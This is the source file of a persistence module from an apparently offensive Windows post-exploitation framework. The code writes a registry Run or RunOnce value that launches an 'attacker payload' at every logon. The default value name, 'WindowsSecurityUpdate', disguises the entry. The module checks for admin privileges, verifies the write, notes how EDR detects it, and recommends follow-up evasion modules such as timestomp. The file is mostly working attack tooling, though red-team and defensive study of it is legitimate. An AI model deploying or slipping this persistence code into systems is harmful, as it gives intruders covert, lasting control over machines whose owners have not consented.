"""
winxploit.modules.persistence.registry_run - Registry Run Key Persistence
==========================================================================

Establishes persistence by creating a value under the Windows
``Run`` or ``RunOnce`` registry keys (HKCU or HKLM).  When the user logs
on (HKCU) or the machine starts (HKLM), Windows automatically launches
every program listed under these keys.

**Mechanism**:

- ``HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run``
  Values under this key execute in the context of the current user at
  each interactive logon.

- ``HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run``
  Values here execute for *all* users at logon.  Writing to HKLM
  requires local Administrator privileges.

- ``...\\RunOnce`` variant: same behaviour but the entry is deleted by
  Windows after it fires once (useful for one-shot callbacks).

OPSEC considerations:
    - **MEDIUM**: Run keys are well-known persistence locations and are
      actively monitored by most EDR/AV products.  Sysmon Event ID 13
      (Registry Value Set) will capture the modification.  Autoruns and
      similar forensic tools enumerate these keys by default.

Prerequisites:
    - For HKCU: any user-level session.
    - For HKLM: local Administrator access.

MITRE ATT&CK: T1547.001 (Boot or Logon Autostart Execution: Registry
               Run Keys / Startup Folder)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_HKCU_RUN = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
_HKCU_RUNONCE = r"HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce"
_HKLM_RUN = r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run"
_HKLM_RUNONCE = r"HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce"

_KEY_MAP: dict[tuple[str, str], str] = {
    ("hkcu", "run"): _HKCU_RUN,
    ("hkcu", "runonce"): _HKCU_RUNONCE,
    ("hklm", "run"): _HKLM_RUN,
    ("hklm", "runonce"): _HKLM_RUNONCE,
}


# ---------------------------------------------------------------------------
# Helper: build the full payload command string
# ---------------------------------------------------------------------------

def _build_payload_value(payload_path: str, payload_args: str | None) -> str:
    """Return the registry value data for the Run key entry."""
    if payload_args:
        return f'"{payload_path}" {payload_args}'
    return f'"{payload_path}"'


class RegistryRunPersistence(BaseModule):
    """Establish persistence via HKCU/HKLM Run or RunOnce registry keys.

    The module creates a named value under the selected registry key that
    points to the attacker payload.  On user logon (HKCU) or system start
    (HKLM), Windows automatically executes the program.  Full cleanup is
    supported by deleting the registry value.

    Workflow:
        1. Validate the target hive and key type.
        2. Check whether the target key already contains a conflicting value.
        3. Write the value with ``reg add``.
        4. Verify the value was written correctly with ``reg query``.
        5. Record the artifact for cleanup tracking.
    """

    # -- Module metadata ----------------------------------------------------

    name = "persistence/registry_run"
    description = (
        "Persist via HKCU/HKLM Run or RunOnce registry keys -- executes "
        "payload at every user logon or system startup"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1547/001/",
        "https://docs.microsoft.com/en-us/windows/win32/setupapi/run-and-runonce-registry-keys",
        "https://www.microsoftpressstore.com/articles/article.aspx?p=2762082&seqNum=2",
    ]
    mitre_attack = ["T1547.001"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Registry value creation (Sysmon Event ID 13)",
        "Process creation at logon (Sysmon Event ID 1)",
        "Visible in Autoruns / Sysinternals tools",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Internal state -----------------------------------------------------

    _value_written: bool
    _reg_key: str
    _value_name: str

    def __init__(self) -> None:
        self._value_written = False
        self._reg_key = ""
        self._value_name = ""
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="HIVE",
            description="Registry hive (hkcu = current user, hklm = local machine)",
            option_type=OptionType.ENUM,
            required=True,
            default="hkcu",
            choices=["hkcu", "hklm"],
        )
        self.register_option(
            name="KEY_TYPE",
            description="Key type (run = persistent, runonce = single execution)",
            option_type=OptionType.ENUM,
            required=True,
            default="run",
            choices=["run", "runonce"],
        )
        self.register_option(
            name="VALUE_NAME",
            description="Registry value name (visible in Autoruns)",
            option_type=OptionType.STRING,
            required=True,
            default="WindowsSecurityUpdate",
        )
        self.register_option(
            name="PAYLOAD_PATH",
            description="Full path to the payload binary on the target",
            option_type=OptionType.PATH,
            required=True,
        )
        self.register_option(
            name="PAYLOAD_ARGS",
            description="Optional command-line arguments for the payload",
            option_type=OptionType.STRING,
            required=False,
            default="",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Determine whether registry Run key persistence is feasible.

        Checks performed:
            1. Validate that the target OS is Windows.
            2. If HKLM is selected, verify Administrator privileges.
            3. Verify the target registry key is accessible.
            4. Check for pre-existing value name conflicts.
        """
        hive = str(self.get_option("HIVE")).lower()
        key_type = str(self.get_option("KEY_TYPE")).lower()
        value_name = self.get_option("VALUE_NAME")
        reg_key = _KEY_MAP.get((hive, key_type))

        if not reg_key:
            return CheckResult.not_vulnerable(
                details=f"Invalid hive/key_type combination: {hive}/{key_type}"
            )

        try:
            # OS check
            stdout, _, rc = await self._exec(session, "ver")
            if rc != 0:
                return CheckResult.not_vulnerable(
                    details="Unable to determine OS version"
                )
            if "windows" not in stdout.lower():
                return CheckResult.not_vulnerable(
                    details="Target does not appear to be a Windows system"
                )

            # Privilege check for HKLM
            if hive == "hklm":
                priv_ok = await self._is_admin(session)
                if not priv_ok:
                    return CheckResult.not_vulnerable(
                        details=(
                            "HKLM Run key requires local Administrator "
                            "privileges which are not available"
                        )
                    )

            # Verify key is accessible
            stdout, _, rc = await self._exec(
                session, f'reg query "{reg_key}" 2>nul'
            )
            if rc != 0:
                return CheckResult.not_vulnerable(
                    details=f"Unable to access registry key: {reg_key}"
                )

            # Check for existing value
            conflict = await self._value_exists(session, reg_key, value_name)
            if conflict:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.8,
                    details=(
                        f"Registry key accessible but value '{value_name}' "
                        f"already exists in {reg_key} -- will overwrite"
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"Registry Run key persistence is available via "
                    f"{reg_key} (value '{value_name}' is free)"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Install registry Run key persistence.

        Steps:
            1. Resolve registry key path from HIVE and KEY_TYPE options.
            2. Build the payload value string.
            3. Write the registry value with ``reg add``.
            4. Verify the value by reading it back.
            5. Record the artifact for future cleanup.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Persistence -- Registry Run Key")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        hive = str(self.get_option("HIVE")).lower()
        key_type = str(self.get_option("KEY_TYPE")).lower()
        value_name = self.get_option("VALUE_NAME")
        payload_path = self.get_option("PAYLOAD_PATH")
        payload_args = self.get_option("PAYLOAD_ARGS") or ""

        reg_key = _KEY_MAP.get((hive, key_type))
        if not reg_key:
            return ModuleResult.failure(
                error=f"Invalid hive/key_type combination: {hive}/{key_type}"
            )

        self._reg_key = reg_key
        self._value_name = value_name
        payload_value = _build_payload_value(payload_path, payload_args)

        output_lines.append(f"[*] Registry key  : {reg_key}")
        output_lines.append(f"[*] Value name    : {value_name}")
        output_lines.append(f"[*] Value data    : {payload_value}")
        output_lines.append("")

        try:
            # Step 1: Check privileges for HKLM
            if hive == "hklm":
                output_lines.append("[*] Verifying Administrator privileges for HKLM ...")
                priv_ok = await self._is_admin(session)
                if not priv_ok:
                    return ModuleResult.failure(
                        error="HKLM Run key requires Administrator privileges",
                        output="\n".join(output_lines),
                    )
                output_lines.append("[+] Administrator privileges confirmed")
                output_lines.append("")

            # Step 2: Check for existing value
            output_lines.append("[*] Checking for existing value ...")
            exists = await self._value_exists(session, reg_key, value_name)
            if exists:
                output_lines.append(
                    f"[!] Value '{value_name}' already exists -- will overwrite"
                )
                # Back up existing value
                backup = await self._read_value(session, reg_key, value_name)
                if backup:
                    output_lines.append(f"[*] Existing value data: {backup}")
            else:
                output_lines.append(f"[+] Value '{value_name}' is available")
            output_lines.append("")

            # Step 3: Write the registry value
            output_lines.append("[*] Writing registry value ...")
            write_cmd = (
                f'reg add "{reg_key}" /v "{value_name}" '
                f'/t REG_SZ /d "{payload_value}" /f'
            )
            stdout, stderr, rc = await self._exec(session, write_cmd)

            if rc != 0:
                error_detail = stderr.strip() or stdout.strip()
                return ModuleResult.failure(
                    error=f"Failed to write registry value: {error_detail}",
                    output="\n".join(output_lines),
                )

            self._value_written = True
            output_lines.append("[+] Registry value written successfully")

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=f"{reg_key}\\{value_name}",
                    action=ArtifactAction.CREATED,
                    cleanup_command=(
                        f'reg delete "{reg_key}" /v "{value_name}" /f'
                    ),
                    description=(
                        f"Run key persistence: {value_name} -> {payload_value}"
                    ),
                )
            )
            output_lines.append("")

            # Step 4: Verify
            output_lines.append("[*] Verifying registry value ...")
            readback = await self._read_value(session, reg_key, value_name)
            if readback:
                output_lines.append(f"[+] Verified: {value_name} = {readback}")
            else:
                output_lines.append(
                    "[!] Could not verify value (may still be written)"
                )
            output_lines.append("")

            # Step 5: Payload file existence check
            output_lines.append("[*] Checking payload file exists ...")
            stdout, _, rc = await self._exec(
                session,
                f'if exist "{payload_path}" (echo EXISTS) else (echo MISSING)',
            )
            if "EXISTS" in stdout.upper():
                output_lines.append(f"[+] Payload file confirmed: {payload_path}")
            else:
                output_lines.append(
                    f"[!] Payload file not found at {payload_path} -- "
                    "ensure it is deployed before next logon"
                )

            # Summary
            output_lines.append("")
            output_lines.append("[*] Persistence trigger:")
            if key_type == "run":
                output_lines.append(
                    "    Payload will execute at every user logon"
                )
            else:
                output_lines.append(
                    "    Payload will execute once at next logon (RunOnce)"
                )

            if hive == "hkcu":
                output_lines.append(
                    "    Scope: current user only"
                )
            else:
                output_lines.append(
                    "    Scope: all users on the machine"
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Registry Run key persistence failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  PERSISTENCE INSTALLED")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": "registry_run_key",
                "hive": hive,
                "key_type": key_type,
                "registry_key": reg_key,
                "value_name": value_name,
                "value_data": payload_value,
                "payload_path": payload_path,
                "payload_args": payload_args,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1547.001"],
            next_recommended=[
                "persistence/scheduled_task",
                "persistence/com_hijack",
                "evasion/timestomp",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the registry Run key value to undo persistence.

        Returns ``True`` if the registry value was successfully removed.
        """
        if not self._value_written:
            return True

        if not self._reg_key or not self._value_name:
            return False

        try:
            del_cmd = (
                f'reg delete "{self._reg_key}" /v "{self._value_name}" /f'
            )
            _, _, rc = await self._exec(session, del_cmd)
            if rc == 0:
                self._value_written = False
                return True

            # Double-check: value may have already been removed (RunOnce)
            exists = await self._value_exists(
                session, self._reg_key, self._value_name
            )
            if not exists:
                self._value_written = False
                return True

            return False
        except Exception:
            return False

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _is_admin(self, session: Any) -> bool:
        """Return ``True`` if the current session has Administrator access."""
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0:
            return False
        # Check for Administrators group SID or High integrity
        return (
            "S-1-5-32-544" in stdout
            and "high mandatory level" in stdout.lower()
        ) or "system mandatory level" in stdout.lower()

    async def _value_exists(
        self, session: Any, reg_key: str, value_name: str
    ) -> bool:
        """Return ``True`` if a specific value name exists under a reg key."""
        stdout, _, rc = await self._exec(
            session,
            f'reg query "{reg_key}" /v "{value_name}" 2>nul',
        )
        return rc == 0 and value_name.lower() in stdout.lower()

    async def _read_value(
        self, session: Any, reg_key: str, value_name: str
    ) -> str:
        """Read and return the data for a specific registry value."""
        stdout, _, rc = await self._exec(
            session,
            f'reg query "{reg_key}" /v "{value_name}" 2>nul',
        )
        if rc != 0 or not stdout:
            return ""
        # Parse reg query output: <ValueName>    REG_SZ    <data>
        match = re.search(
            rf"{re.escape(value_name)}\s+REG_\w+\s+(.+)",
            stdout,
            re.IGNORECASE,
        )
        return match.group(1).strip() if match else ""
